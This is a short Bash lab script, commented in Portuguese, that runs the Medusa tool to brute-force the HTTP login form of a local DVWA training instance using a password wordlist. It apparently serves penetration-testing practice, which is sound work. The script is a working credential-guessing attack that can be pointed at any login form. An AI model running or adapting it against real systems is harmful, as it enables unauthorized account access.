#!/usr/bin/env bash
# Laboratorio controlado (DVWA local). Nunca use contra sistemas de terceiros.
# Uso: ./ataque-medusa.sh <IP_DO_ALVO> <USUARIO>
set -euo pipefail

ALVO="${1:?Informe o IP do alvo do laboratorio}"
USUARIO="${2:-admin}"
WORDLIST="$(dirname "$0")/../wordlists/senhas-lab.txt"

medusa -h "$ALVO" -u "$USUARIO" -P "$WORDLIST" -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m "FAIL=Login failed" -t 4
